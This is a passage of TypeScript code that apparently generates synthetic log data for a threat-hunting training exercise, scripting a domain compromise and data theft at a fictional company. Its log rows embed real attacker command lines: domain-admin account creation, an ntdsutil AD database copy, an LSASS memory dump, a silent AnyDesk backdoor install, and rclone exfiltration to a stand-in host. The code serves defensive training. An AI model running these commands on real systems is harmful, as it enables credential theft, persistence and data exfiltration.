    Account: `${NB}\\svc_sqlbak`, AccountType: "User", SubjectUserName: "svc_sqlbak", TargetUserName: "svc_sqlbak", TargetDomainName: NB, TargetServerName: "KC-DC01",
    ProcessName: "C:\\Windows\\System32\\mstsc.exe", IpAddress: "-", IpPort: "-",
  });
  // B5: svc_sqlbak's first interactive logon on a DC.
  b.rdp(at(10, 22, 58, 2), "KC-DC01", "svc_sqlbak", SUP_IP, SUP, true);
  // B6: the new domain admin.
  const dcShell = b.proc(at(10, 23, 1, 50), "KC-DC01", "svc_sqlbak", "cmd.exe", "C:\\Windows\\System32", "\"C:\\Windows\\system32\\cmd.exe\"", "explorer.exe", "C:\\Windows\\Explorer.EXE", { grand: "userinit.exe", se4688: true });
  b.proc(at(10, 23, 2, 44), "KC-DC01", "svc_sqlbak", "net.exe", "C:\\Windows\\System32", "net  user kc.support Kc!Supp0rt2026 /add /domain", "cmd.exe", "\"C:\\Windows\\system32\\cmd.exe\"", { ppid: dcShell, grand: "explorer.exe", se4688: true });
  b.proc(at(10, 23, 2, 44), "KC-DC01", "svc_sqlbak", "net1.exe", "C:\\Windows\\System32", "C:\\Windows\\system32\\net1  user kc.support Kc!Supp0rt2026 /add /domain", "net.exe", "net  user kc.support Kc!Supp0rt2026 /add /domain", { grand: "cmd.exe" });
  for (const id of [4720, 4722, 4724, 4738]) {
    b.ev(at(10, 23, 2, 44), "KC-DC01", id, { Account: `${NB}\\svc_sqlbak`, AccountType: "User", SubjectUserName: "svc_sqlbak", TargetUserName: "kc.support", TargetDomainName: NB, TargetSid: sidOf("kc.support") });
  }
  b.proc(at(10, 23, 2, 59), "KC-DC01", "svc_sqlbak", "net.exe", "C:\\Windows\\System32", "net  group \"Domain Admins\" kc.support /add /domain", "cmd.exe", "\"C:\\Windows\\system32\\cmd.exe\"", { ppid: dcShell, grand: "explorer.exe", se4688: true });
  b.ev(at(10, 23, 2, 59), "KC-DC01", 4728, {
    Account: `${NB}\\svc_sqlbak`, AccountType: "User", SubjectUserName: "svc_sqlbak", TargetUserName: "Domain Admins", TargetDomainName: NB, TargetSid: `${SID}-512`,
    MemberName: "CN=kc.support,CN=Users,DC=kittering,DC=example", MemberSid: sidOf("kc.support"),
  });
  // B7: ntdsutil install-from-media copy.
  b.proc(at(10, 23, 9, 18), "KC-DC01", "svc_sqlbak", "ntdsutil.exe", "C:\\Windows\\System32", "ntdsutil.exe  \"ac i ntds\" \"ifm\" \"create full C:\\ProgramData\\ifm\" q q", "cmd.exe", "\"C:\\Windows\\system32\\cmd.exe\"", { ppid: dcShell, grand: "explorer.exe", se4688: true });
  const ifm: [string, string, number][] = [
    ["ntds.dit", "C:\\ProgramData\\ifm\\Active Directory", 125_829_120], ["ntds.jfm", "C:\\ProgramData\\ifm\\Active Directory", 16_384],
    ["SYSTEM", "C:\\ProgramData\\ifm\\registry", 18_874_368], ["SECURITY", "C:\\ProgramData\\ifm\\registry", 65_536],
  ];
  const ntdsCmd = "ntdsutil.exe  \"ac i ntds\" \"ifm\" \"create full C:\\ProgramData\\ifm\" q q";
  ifm.forEach(([n, f, s], i) => b.file(at(10, 23, 9, 41 + i * 6), "KC-DC01", "FileCreated", n, f, s, "ntdsutil.exe", ntdsCmd, "svc_sqlbak"));
  // B8: off the DC to the beachhead, then removed from the DC.
  const robo = "robocopy  C:\\ProgramData\\ifm \\\\KC-P2-SUP01\\C$\\ProgramData\\ifm /E";
  b.proc(at(10, 23, 14, 51), "KC-DC01", "svc_sqlbak", "Robocopy.exe", "C:\\Windows\\System32", robo, "cmd.exe", "\"C:\\Windows\\system32\\cmd.exe\"", { ppid: dcShell, grand: "explorer.exe", se4688: true });
  b.logon(at(10, 23, 14, 52), SUP, "svc_sqlbak", 3, HOST_IP["KC-DC01"], { ws: "KC-DC01", admin: true });
  ifm.forEach(([n, f, s], i) => b.file(at(10, 23, 14, 55 + i * 4), SUP, "FileCreated", n, f, s, "", "", "", { smb: { ip: HOST_IP["KC-DC01"], account: `${NB}\\svc_sqlbak`, share: "C$" } }));
  b.proc(at(10, 23, 16, 30), "KC-DC01", "svc_sqlbak", "cmd.exe", "C:\\Windows\\System32", "cmd.exe /c rmdir /s /q C:\\ProgramData\\ifm", "cmd.exe", "\"C:\\Windows\\system32\\cmd.exe\"", { ppid: dcShell, grand: "explorer.exe", se4688: true });
  ifm.forEach(([n, f], i) => b.file(at(10, 23, 16, 31 + i), "KC-DC01", "FileDeleted", n, f, null, "cmd.exe", "cmd.exe /c rmdir /s /q C:\\ProgramData\\ifm", "svc_sqlbak"));

  // B9: kc.support to the backup server, Veeam's stored credentials read.
  b.ev(at(10, 23, 24, 20), SUP, 4648, { Account: `${NB}\\svc_sqlbak`, AccountType: "User", SubjectUserName: "svc_sqlbak", TargetUserName: "kc.support", TargetDomainName: NB, TargetServerName: "KC-BKP01", ProcessName: "C:\\Windows\\System32\\mstsc.exe", IpAddress: "-", IpPort: "-" });
  b.tgt(at(10, 23, 24, 33), "KC-DC02", "kc.support", SUP_IP);
  b.rdp(at(10, 23, 24, 37), "KC-BKP01", "kc.support", SUP_IP, SUP, true);
  b.file(at(10, 23, 26, 2), "KC-BKP01", "FileCreated", "vb.ps1", "C:\\ProgramData", 4_812, "rdpclip.exe", "rdpclip", "kc.support");
  b.proc(at(10, 23, 27, 14), "KC-BKP01", "kc.support", "powershell.exe", "C:\\Windows\\System32\\WindowsPowerShell\\v1.0", "powershell.exe  -ep bypass -f C:\\ProgramData\\vb.ps1", "cmd.exe", "\"C:\\Windows\\system32\\cmd.exe\"", { grand: "explorer.exe", se4688: true });
  // B10: Entra Connect syncs the new account to the cloud.
  b.audit.push({
    TimeGenerated: at(10, 23, 31, 8), OperationName: "Add user", Category: "UserManagement", Result: "success",
    InitiatedBy: { app: { displayName: "ConnectSyncProvisioning_KC-SYNC01_5d1c07e2", appId: "6c1f4a2e-93b7-4d05-a8f1-2b9e7c40d318", servicePrincipalId: "0e8d3b51-27c4-4f6a-9b12-7a4c5e90f163" } },
    TargetResources: [{ displayName: "kc.support", userPrincipalName: `kc.support@${DOMAIN}`, type: "User", id: "5a7e09c3-1b2d-4e6f-8a90-c4d2e7f1b386", modifiedProperties: [{ displayName: "OnPremisesSecurityIdentifier", newValue: `"${sidOf("kc.support")}"` }] }],
    LoggedByService: "Core Directory", CorrelationId: "9b3f6d21-4c8e-4a57-b0e2-71d5f8c3a904",
  });
  // B11: AnyDesk installed as a service from m.hesketh's session (local admin on SUP01).
  const adCmd = "C:\\ProgramData\\ad\\AnyDesk.exe --install \"C:\\ProgramData\\AnyDesk\" --start-with-win --silent";
  b.file(at(10, 23, 40, 2), SUP, "FileCreated", "AnyDesk.exe", "C:\\ProgramData\\ad", 5_312_568, "rdpclip.exe", "rdpclip", "m.hesketh");
  b.proc(at(10, 23, 41, 9), SUP, "m.hesketh", "AnyDesk.exe", "C:\\ProgramData\\ad", adCmd, "cmd.exe", "\"C:\\Windows\\system32\\cmd.exe\"", { ppid: shell2, grand: "explorer.exe", se4688: true });
  b.file(at(10, 23, 41, 13), SUP, "FileCreated", "AnyDesk.exe", "C:\\ProgramData\\AnyDesk", 5_312_568, "AnyDesk.exe", adCmd, "m.hesketh");
  b.ev(at(10, 23, 41, 15), SUP, 4697, {
    Account: `${NB}\\m.hesketh`, AccountType: "User", SubjectUserName: "m.hesketh", SubjectLogonId: b.sessionOf(SUP, "m.hesketh"), ServiceName: "AnyDesk", ServiceFileName: "\"C:\\ProgramData\\AnyDesk\\AnyDesk.exe\" --service",
    ServiceType: "0x10", ServiceStartType: "2", ServiceAccount: "LocalSystem",
  });
  b.proc(at(10, 23, 41, 16), SUP, "system", "AnyDesk.exe", "C:\\ProgramData\\AnyDesk", "\"C:\\ProgramData\\AnyDesk\\AnyDesk.exe\" --service", "services.exe", "C:\\Windows\\system32\\services.exe", { domain: "NT AUTHORITY", integrity: "System", grand: "wininit.exe" });
  const adPort1 = b.net(at(10, 23, 41, 22), SUP, ANYDESK_RELAY, 443, "AnyDesk.exe", "\"C:\\ProgramData\\AnyDesk\\AnyDesk.exe\" --service", "system", { url: "relay-4c1f0a9e.anydesk.example" });
  b.fwd(at(11, 6, 40, 51), SUP_IP, ANYDESK_RELAY, 443, 1_904_512, 2_377_018, 25_169, { host: "relay-4c1f0a9e.anydesk.example", app: "AnyDesk", policy: "plant2-egress", sport: adPort1 });
  // B12, B13: kc.support to the file server, LSASS dumped (the ASR rule is in audit mode on servers).
  b.ev(at(10, 23, 52, 4), SUP, 4648, { Account: `${NB}\\svc_sqlbak`, AccountType: "User", SubjectUserName: "svc_sqlbak", TargetUserName: "kc.support", TargetDomainName: NB, TargetServerName: "KC-FS02", ProcessName: "C:\\Windows\\System32\\mstsc.exe", IpAddress: "-", IpPort: "-" });
  b.rdp(at(10, 23, 52, 20), "KC-FS02", "kc.support", SUP_IP, SUP, true);
  if (c.lisleOnFs02) b.rdp(at(10, 22, 5, 41), "KC-FS02", "adm.k.lisle", HOST_IP["KC-JMP01"], "KC-JMP01", true);
  const fsShell = b.proc(at(10, 23, 57, 2), "KC-FS02", "kc.support", "cmd.exe", "C:\\Windows\\System32", "\"C:\\Windows\\system32\\cmd.exe\"", "explorer.exe", "C:\\Windows\\Explorer.EXE", { grand: "userinit.exe", se4688: true });
  const dump = "rundll32.exe  C:\\Windows\\System32\\comsvcs.dll, MiniDump 708 C:\\ProgramData\\lsass.dmp full";
  b.proc(at(10, 23, 58, 47), "KC-FS02", "kc.support", "rundll32.exe", "C:\\Windows\\System32", dump, "cmd.exe", "\"C:\\Windows\\system32\\cmd.exe\"", { ppid: fsShell, grand: "explorer.exe", se4688: true });
  b.file(at(10, 23, 58, 52), "KC-FS02", "FileCreated", "lsass.dmp", "C:\\ProgramData", 61_407_232, "rundll32.exe", dump, "kc.support");
  if (c.sqlShare) b.logon(at(11, 0, 2, 13), "KC-SQL01", "kc.support", 3, HOST_IP["KC-FS02"], { ws: "KC-FS02" });

  // C1: WinRAR staging.
  b.file(at(11, 0, 11, 40), "KC-FS02", "FileCreated", "Rar.exe", "C:\\ProgramData\\wr", 762_336, "rdpclip.exe", "rdpclip", "kc.support");
  const rarE = "C:\\ProgramData\\wr\\Rar.exe a -m0 -v4g -hp[redacted] C:\\ProgramData\\s\\e.rar \"D:\\Shares\\Engineering\\Customer Programs\\\"";
  const rarH = "C:\\ProgramData\\wr\\Rar.exe a -m0 -hp[redacted] C:\\ProgramData\\s\\h.rar D:\\Shares\\HR\\Payroll\\";
  b.proc(at(11, 0, 12, 30), "KC-FS02", "kc.support", "Rar.exe", "C:\\ProgramData\\wr", rarE, "cmd.exe", "\"C:\\Windows\\system32\\cmd.exe\"", { ppid: fsShell, grand: "explorer.exe", se4688: true });
  const GIB4 = 4_294_967_296;
  for (let i = 1; i <= 8; i++) {
    const size = i < 8 ? GIB4 : 33_900_000_000 - 7 * GIB4;
    b.file(at(11, 0, 12 + i * 3, 10 + i * 4), "KC-FS02", "FileCreated", `e.part${i}.rar`, "C:\\ProgramData\\s", size, "Rar.exe", rarE, "kc.support");
  }
  b.proc(at(11, 0, 37, 2), "KC-FS02", "kc.support", "Rar.exe", "C:\\ProgramData\\wr", rarH, "cmd.exe", "\"C:\\Windows\\system32\\cmd.exe\"", { ppid: fsShell, grand: "explorer.exe", se4688: true });
  b.file(at(11, 0, 38, 55), "KC-FS02", "FileCreated", "h.rar", "C:\\ProgramData\\s", 709_882_417, "Rar.exe", rarH, "kc.support");
  // C2: rclone to the actor's S3-compatible storage. One connection per session; the firewall's close record carries the bytes.
  b.file(at(11, 0, 39, 30), "KC-FS02", "FileCreated", "rclone.exe", "C:\\ProgramData\\rc", 61_755_904, "rdpclip.exe", "rdpclip", "kc.support");
  b.file(at(11, 0, 39, 44), "KC-FS02", "FileCreated", "rc.conf", "C:\\ProgramData\\rc", 214, "rdpclip.exe", "rdpclip", "kc.support");
  const rc = "C:\\ProgramData\\rc\\rclone.exe copy C:\\ProgramData\\s kc:kc-arch --config C:\\ProgramData\\rc\\rc.conf --transfers 8 --no-check-certificate";
  b.proc(at(11, 0, 41, 0), "KC-FS02", "kc.support", "rclone.exe", "C:\\ProgramData\\rc", rc, "cmd.exe", "\"C:\\Windows\\system32\\cmd.exe\"", { ppid: fsShell, grand: "explorer.exe", se4688: true });
  const startC2 = Date.parse(at(11, 0, 41, 2)), endC2 = Date.parse(at(11, 3, 52, 16));
  c.exfil.forEach(([dst, bytes], i) => {
    const wave = Math.floor(i / 8);
    const start = new Date(startC2 + (wave * 7_800 + (i % 8) * 9) * 1000).toISOString().replace(/\.\d{3}Z$/, "Z");
    const end = i === c.exfil.length - 1 ? new Date(endC2).toISOString().replace(/\.\d{3}Z$/, "Z") : addSec(start, (wave ? 2_500 : 5_400) + (i % 8) * (wave ? 80 : 140) + b.int(60));
    const sport = b.net(start, "KC-FS02", dst, 443, "rclone.exe", rc, "kc.support", { url: EXFIL_HOST });
    b.fwd(end, HOST_IP["KC-FS02"], dst, 443, bytes, Math.round(bytes / 180), Math.round((Date.parse(end) - Date.parse(start)) / 1000), { host: EXFIL_HOST, app: "HTTPS.BROWSER", sport });
  });
  // C3: cleanup.
  const del = "cmd.exe /c del /q C:\\ProgramData\\s\\*.rar C:\\ProgramData\\lsass.dmp";
  b.proc(at(11, 4, 5, 33), "KC-FS02", "kc.support", "cmd.exe", "C:\\Windows\\System32", del, "cmd.exe", "\"C:\\Windows\\system32\\cmd.exe\"", { ppid: fsShell, grand: "explorer.exe", se4688: true });
  [...Array.from({ length: 8 }, (_, i) => `e.part${i + 1}.rar`), "h.rar"].forEach((n, i) => b.file(at(11, 4, 5, 34 + i), "KC-FS02", "FileDeleted", n, "C:\\ProgramData\\s", null, "cmd.exe", del, "kc.support"));
  b.file(at(11, 4, 5, 44), "KC-FS02", "FileDeleted", "lsass.dmp", "C:\\ProgramData", null, "cmd.exe", del, "kc.support");
  // C4: the AnyDesk session the next morning (start and end are in connection_trace.txt).
  const adPort2 = b.net(at(11, 6, 41, 9), SUP, ANYDESK_RELAY, 443, "AnyDesk.exe", "\"C:\\ProgramData\\AnyDesk\\AnyDesk.exe\" --service", "system", { url: "relay-4c1f0a9e.anydesk.example" });
  b.fwd(at(11, 7, 12, 44), SUP_IP, ANYDESK_RELAY, 443, 38_204_771, 6_118_904, 1_895, { host: "relay-4c1f0a9e.anydesk.example", app: "AnyDesk", policy: "plant2-egress", sport: adPort2 });
  b.file(at(11, 6, 41, 12), SUP, "FileModified", "connection_trace.txt", "C:\\ProgramData\\AnyDesk", 412, "AnyDesk.exe", "\"C:\\ProgramData\\AnyDesk\\AnyDesk.exe\" --service", "system");
  b.file(at(11, 7, 12, 40), SUP, "FileModified", "connection_trace.txt", "C:\\ProgramData\\AnyDesk", 498, "AnyDesk.exe", "\"C:\\ProgramData\\AnyDesk\\AnyDesk.exe\" --service", "system");
  // C5: the real Mel, from home, with MFA.
  b.signin(at(11, 7, 55, 12), "m.hesketh", MEL_HOME, { AppDisplayName: "Office 365 Exchange Online", AuthenticationRequirement: "multiFactorAuthentication" });
}

// ─── Assembly ─────────────────────────────────────────────────────────────────

const col = (name: string, type: MissionTable["columns"][number]["type"] = "string") => ({ name, type });
const MDE_TIME = [col("TimeGenerated", "datetime"), col("Timestamp", "datetime")];

const COLUMNS: Record<string, MissionTable["columns"]> = {
  SecurityEvent: [
    col("TimeGenerated", "datetime"), col("Computer"), col("EventID", "int"), col("Activity"), col("Account"), col("AccountType"), col("SubjectUserName"),
    col("SubjectLogonId"), col("TargetUserName"), col("TargetDomainName"), col("TargetLogonId"), col("TargetSid"), col("LogonType", "int"), col("LogonProcessName"),
    col("AuthenticationPackageName"), col("IpAddress"), col("IpPort"), col("WorkstationName"), col("Status"), col("SubStatus"), col("ServiceName"),
    col("TicketEncryptionType"), col("TicketOptions"), col("TargetServerName"), col("ProcessName"), col("NewProcessName"), col("CommandLine"), col("ParentProcessName"),
    col("ServiceFileName"), col("ServiceType"), col("ServiceStartType"), col("ServiceAccount"), col("MemberName"), col("MemberSid"), col("PrivilegeList"),
  ],
  DeviceProcessEvents: [
    ...MDE_TIME, col("DeviceName"), col("ActionType"), col("AccountDomain"), col("AccountName"), col("FileName"), col("FolderPath"), col("ProcessCommandLine"),
    col("ProcessId", "long"), col("SHA256"), col("ProcessIntegrityLevel"), col("InitiatingProcessFileName"), col("InitiatingProcessCommandLine"),
    col("InitiatingProcessId", "long"), col("InitiatingProcessAccountName"), col("InitiatingProcessParentFileName"),
  ],
  DeviceLogonEvents: [
    ...MDE_TIME, col("DeviceName"), col("ActionType"), col("LogonType"), col("AccountDomain"), col("AccountName"), col("RemoteIP"), col("RemoteDeviceName"),
    col("IsLocalAdmin", "bool"), col("LogonId", "long"), col("Protocol"),
  ],
  DeviceNetworkEvents: [
    ...MDE_TIME, col("DeviceName"), col("ActionType"), col("RemoteIP"), col("RemotePort", "int"), col("RemoteUrl"), col("LocalIP"), col("LocalPort", "int"), col("Protocol"),
    col("InitiatingProcessFileName"), col("InitiatingProcessCommandLine"), col("InitiatingProcessAccountName"),
  ],
  DeviceFileEvents: [
    ...MDE_TIME, col("DeviceName"), col("ActionType"), col("FileName"), col("FolderPath"), col("FileSize", "long"), col("SHA1"), col("InitiatingProcessFileName"),
    col("InitiatingProcessCommandLine"), col("InitiatingProcessAccountName"), col("RequestProtocol"), col("RequestSourceIP"), col("RequestAccountName"), col("ShareName"),
  ],
  CommonSecurityLog: [
    col("TimeGenerated", "datetime"), col("DeviceVendor"), col("DeviceProduct"), col("DeviceEventClassID"), col("Activity"), col("LogSeverity"), col("DeviceAction"),
    col("DeviceEventCategory"), col("SourceIP"), col("SourcePort", "int"), col("DestinationUserName"), col("DestinationIP"), col("DestinationPort", "int"), col("SentBytes", "long"),
    col("ReceivedBytes", "long"), col("Reason"), col("Message"), col("ExternalID"), col("AdditionalExtensions"),
  ],
  SigninLogs: [
    col("TimeGenerated", "datetime"), col("UserPrincipalName"), col("UserDisplayName"), col("AppDisplayName"), col("ClientAppUsed"), col("IPAddress"), col("Location"),
    col("ResultType"), col("ResultDescription"), col("ConditionalAccessStatus"), col("AuthenticationRequirement"), col("UserAgent"), col("IsInteractive", "bool"),
    col("DeviceDetail", "dynamic"), col("CorrelationId"),
  ],
  AuditLogs: [
    col("TimeGenerated", "datetime"), col("OperationName"), col("Category"), col("Result"), col("InitiatedBy", "dynamic"), col("TargetResources", "dynamic"),
    col("LoggedByService"), col("CorrelationId"),
  ],
};

/** Drop empty cells: a missing cell reads as empty in the engine and the grid, and the copy stays small. */
function compact(rows: Row[]): Row[] {
  return rows
    .map(r => Object.fromEntries(Object.entries(r).filter(([, v]) => v !== "" && v !== undefined)))
    .filter(r => String(r.TimeGenerated) < NOW)
    .sort((a, b) => String(a.TimeGenerated).localeCompare(String(b.TimeGenerated)));
}

function build(c: Cast): MissionDataset {
  const b = new Builder(c);
  baseline(b);
  routines(b);
  intrusion(b);
  const data: Record<string, Row[]> = {
    SecurityEvent: b.se, DeviceProcessEvents: b.dpe, DeviceLogonEvents: b.dle, DeviceNetworkEvents: b.dne, DeviceFileEvents: b.dfe,
    CommonSecurityLog: b.csl, SigninLogs: b.sign, AuditLogs: b.audit,
  };
  return { now: NOW, tables: Object.entries(COLUMNS).map(([name, columns]) => ({ name, columns, rows: compact(data[name]) })) };
}

export const NIGHT_SHIFT = { visible: () => build(VISIBLE), shadow: () => build(SHADOW) };

/** Values the room, the console and the tests refer to (visible copy). */
export const NIGHT_SHIFT_FACTS = {
  at, fqdn, mde, DOMAIN, NB, HOST_IP,
  sprayIp: SPRAY_IP,
  night2Ip: VISIBLE.night2Ip,
  tunnel1: VISIBLE.tunnel1,
  tunnel2: "10.73.250.41",
  melHome: MEL_HOME,
  exfilIp: EXFIL_IP,
  exfilHost: EXFIL_HOST,
  veeamIp: VEEAM_IP,
  anydeskRelay: ANYDESK_RELAY,
  anydeskId: "712 448 039",
  fwOut: FW_OUT,
  sprayNames: [...VISIBLE.sprayReal, ...VISIBLE.sprayFake],
  sprayFake: VISIBLE.sprayFake,
  exfilTotalBytes: EXFIL_TOTAL_BYTES,
  kcSupportSid: sidOf("kc.support"),
};
